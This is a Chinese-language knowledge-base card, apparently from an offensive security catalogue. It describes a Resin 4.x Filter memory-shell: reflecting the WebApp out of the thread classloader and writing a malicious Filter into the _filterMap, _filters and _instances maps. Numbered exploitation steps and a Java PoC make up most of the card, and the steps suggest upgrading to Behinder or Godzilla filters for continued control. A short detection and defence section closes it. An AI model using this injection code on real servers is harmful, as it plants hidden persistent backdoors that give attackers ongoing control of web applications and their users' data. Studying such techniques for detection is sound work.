---
id: web-java-component-resin-filter-memshell-internal-maps
title: Resin 4.x Filter 内存马（内部结构直写）：反射 caucho.application 取 WebApp，向 _filterMap/_filters/_instances 注入 FilterMapping、FilterConfigImpl 与 Filter 实例
type: scenario
domain: web
path: web/java/component
technique: resin-filter-memshell-internal-map-registration
aliases:
- Resin 内存马
- Resin Filter 内存马
- caucho.application
- FilterMapper buildDispatchChain
- _filterMap 注入
- Resin 动态注册 Filter
tags:
- java
- resin
- memshell
- filter
- reflection
- persistence
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V764
  verified_at: '2026-11-14T15:54:00+08:00'
  notes: 已对照原文与19张截图核对：ServletInvocation.service 调 _filterChain.doFilter、WebApp.buildInvocation→FilterMapper.buildDispatchChain 遍历 _filterMap(ArrayList<FilterMapping>) 取 filterName→FilterManager.createFilter（先 _filters 取 FilterConfigImpl 为空即抛，再 _instances 取实例，未命中才建并 put）、addFilter(chain,filter) 与 setFilterChain，均与截图（img07/09/11-16/19）一致；注入代码（Thread contextClassLoader→_attributes→caucho.application→_filterMapper/_filterManager，三表写入 FilterMapping.setURLRegexp("/*")/FilterConfigImpl/Filter 实例，AbstractTranslet+defineClass）与原文一致。medium 定级如实：原文未展示恶意 Filter 请求成功的最终效果截图（img18 仅为 Evaluate 取到 FilterMapper），机制靠源码与断点结构验证。dedup：与既有 addFilterMapping 卡同容器同目标但取 WebApp 路径（getContextRequest vs 线程 ClassLoader）与注册方式（公开 API vs 三张内部表直写）不同，属变体（related，不合并），其余容器卡不同容器。affected_versions 未设置合理（原文 4.0.66 仅为实验环境）。BCEL 演示 servlet 的 skipped 理由成立。未对真实目标验证。
---

## 一句话结论

在 Resin 4.x 上已有 JVM 代码执行后，可以绕过 `WebApp.addFilterMapping()` API，直接反射拿到 WebApp，向 `FilterMapper._filterMap`（`ArrayList<FilterMapping>`）、`FilterManager._filters`（filterName→`FilterConfigImpl`）、`FilterManager._instances`（filterName→Filter 实例）三处写入恶意数据；容器下一次 `buildDispatchChain` 构建过滤器链时会调用恶意 Filter 的 `doFilter`，从而形成驻留内存的 Filter 内存马。

## 原理

- Resin 请求入口：`com.caucho.server.dispatch.ServletInvocation.service()` 直接执行 `this._filterChain.doFilter(request,response)`；整条过滤器链在 `WebApp.buildInvocation()` → `FilterMapper.buildDispatchChain()` 中构建。
- `buildDispatchChain` 的逻辑（原文 Debug 逐行确认）：加锁遍历 `this._filterMap`（`ArrayList`，元素为 `FilterMapping`），对每条映射调用 `map.isMatch(invocation)`；命中后取 `map.getFilterName()`，再调用 `this._filterManager.createFilter(filterName)` 取 Filter 实例、`this._filterManager.getFilter(filterName)` 取 config，最后 `addFilter(chain, filter)` 串入链并 `invocation.setFilterChain(chain)`。
- `FilterManager.createFilter(filterName)` 的两级缓存：先从 `_filters`（`HashMap`）按 filterName 取出 `FilterConfigImpl`，为空直接抛「is not a known filter」；再从 `_instances`（`HashMap`）按 filterName 取 Filter 实例，命中即返回；未命中才用 `InjectionManager` 按 config 的 filterClass 创建并 `_instances.put(filterName, filter)`。
- 因此内存马只需写三处：`_filterMap` 里加一条含 `filterName` 与 URL 正则（`setURLRegexp("/*")`）的 `FilterMapping`；`_filters` 里放 `filterName → FilterConfigImpl`（`setFilterName`）；`_instances` 里放 `filterName → 恶意 Filter 实例`。容器随后自己完成「配置→实例→入链」。
- 定位 WebApp 的路径与 addFilterMapping 方案不同：当前线程的 `contextClassLoader`（`com.caucho.loader.EnvironmentClassLoader`）持有 `_attributes` Map，其中键 `caucho.application` 就是当前 `WebApp`；再由 WebApp 反射出 `_filterMapper` 与 `_filterManager`。这条路径不依赖 `ServletInvocation.getContextRequest()`，适合该静态方法不可用/被裁剪的环境。
- 恶意 Filter 类通过 `loadClass` 或反射 `ClassLoader.defineClass(byte[],int,int)`（Base64 class）进入 JVM；装载器类可写成继承 `AbstractTranslet`，这样经 TemplatesImpl/反序列化链在静态初始化块或构造块中自动执行注入逻辑。
- 持久性：映射与实例只存在于 WebApp 内存对象中，不写 web.xml，容器重启后消失；注入成功后 URL 匹配即进入恶意 Filter。

## 触发条件

- 目标为 Resin 4.x（原文 4.0.66），攻击者已获得 JVM 内代码执行（反序列化、表达式注入、BeanShell 等）。
- JDK 允许反射访问容器内部字段（JDK 8 常用；高版本模块化可能限制 `setAccessible`）。
- 当前线程上下文类加载器可取到 EnvironmentClassLoader 的 `_attributes`（请求线程内通常成立）。
- 目标未部署会阻断动态 Filter 注册/类定义的 RASP 或安全管理器。
- 原文未展示恶意 Filter 请求成功的最终截图，机制依据为容器源码调用路径与 Debug 结构验证，故 confidence 定为 medium。

## 利用步骤

1. 在可执行 Java 代码的上下文（如反序列化 translet 静态块）中取当前线程：`Thread.currentThread()`。
2. 反射 `contextClassLoader` 字段（父类中）拿到 EnvironmentClassLoader，再反射 `_attributes` 取 `ConcurrentHashMap`，`get("caucho.application")` 得到 WebApp。
3. 从 WebApp 反射 `_filterManager`、`_filterMapper` 两个字段。
4. 加载恶意 Filter 类（`loadClass` 或 `ClassLoader.defineClass` 注入 Base64 class 字节），实例化一个恶意 Filter 对象。
5. 写三张表：
   - `_filterMap`（ArrayList）add 一个 `FilterMapping`，设置 filterName 与 URL 正则 `/*`；
   - `_filters`（HashMap）put `filterName → FilterConfigImpl`（setFilterName 同名）；
   - `_instances`（HashMap）put `filterName → 恶意 Filter 实例`。
6. 访问任意匹配 URL，确认请求进入恶意 Filter（如回显标记/命令执行）；随后可换成冰蝎/哥斯拉 Filter 维持控制。
7. 容器重启后失效，需要重新触发注入。

## PoC

```java
// 1) 取 WebApp：线程上下文类加载器 _attributes["caucho.application"]
Object thread = Thread.currentThread();
Object cl = getField(thread, "contextClassLoader");
java.util.concurrent.ConcurrentHashMap attrs = (java.util.concurrent.ConcurrentHashMap) getField(cl, "_attributes");
Object webApp = attrs.get("caucho.application");
Object filterManager = getField(webApp, "_filterManager");
Object filterMapper  = getField(webApp, "_filterMapper");

// 2) 载入恶意 Filter 类（可先 loadClass，失败再用 defineClass 注入字节码）
Class<?> evilClass = Thread.currentThread().getContextClassLoader().loadClass("com.EvilFilter");
javax.servlet.Filter evil = (javax.servlet.Filter) evilClass.newInstance();

// 3) 写三张表
FilterMapping mapping = new FilterMapping();
mapping.setFilterName("EvilFilter");
mapping.setURLRegexp("/*");
((java.util.ArrayList) getField(filterMapper, "_filterMap")).add(mapping);

FilterConfigImpl config = new FilterConfigImpl();
config.setFilterName("EvilFilter");
((java.util.HashMap) getField(filterManager, "_filters")).put("EvilFilter", config);
((java.util.HashMap) getField(filterManager, "_instances")).put("EvilFilter", evil);
```

`getField` 为原文的反射工具：先 `getDeclaredField`，找不到则回退父类/祖父类字段并 `setAccessible(true)`。

## 变体与关联

- 同一容器更省事的公开 API 方案：`ServletInvocation.getContextRequest().getWebApp()` + `webApp.addFilterMapping(FilterMapping)`，见 [[web-java-component-resin-filter-memshell-webapp-addfiltermapping]]；本卡是不依赖该 API 的内部结构直写变体。
- 其他容器 Filter 内存马结构可对照：[[web-java-component-tomcat-dynamic-filter-memshell]]（StandardContext.addFilterDef/addFilterMapBefore/filterStart）、[[web-java-component-jetty9-servlethandler-filter-memshell]]（ServletHandler._filterPathMappings）、[[web-java-component-glassfish-filter-memshell-webmodule]]（filterDefs/filterMaps/filterConfigs）。
- 定位 WebApp 也可用 java-object-searcher 等 BFS 工具从当前线程对象图按字段名 `com.caucho.server.dispatch.FilterMapper` 搜索，思路见 [[java-memshell-thread-object-graph-field-search]]。
- 边界：容器重启后失效；若 Resin 版本字段名/结构不同（如 `_filters` 改为其他类型）需按源码调整；模块化 JDK 或 RASP 会阻断反射写入。

## 检测与防御

- 检测：heap dump/Arthas vmtool 或 java-object-searcher 检查 `WebApp._filterMapper._filterMap`、`FilterManager._filters/_instances` 中是否存在 web.xml 未声明的 filterName；内存类中出现未知 Filter；同一节点访问任意 URL 都先执行异常逻辑。
- 防御：及时修复反序列化/表达式注入等入口（这是注入内存马的前提）；启用 RASP 监控 Filter 注册与 defineClass；容器升级并最小化可执行代码面；发现后重启容器或按三张表精确移除恶意条目。
- 加固：对 `ClassLoader.defineClass`、`setAccessible` 做运行时监控；限制应用进程内任意反射写容器内部结构的能力。
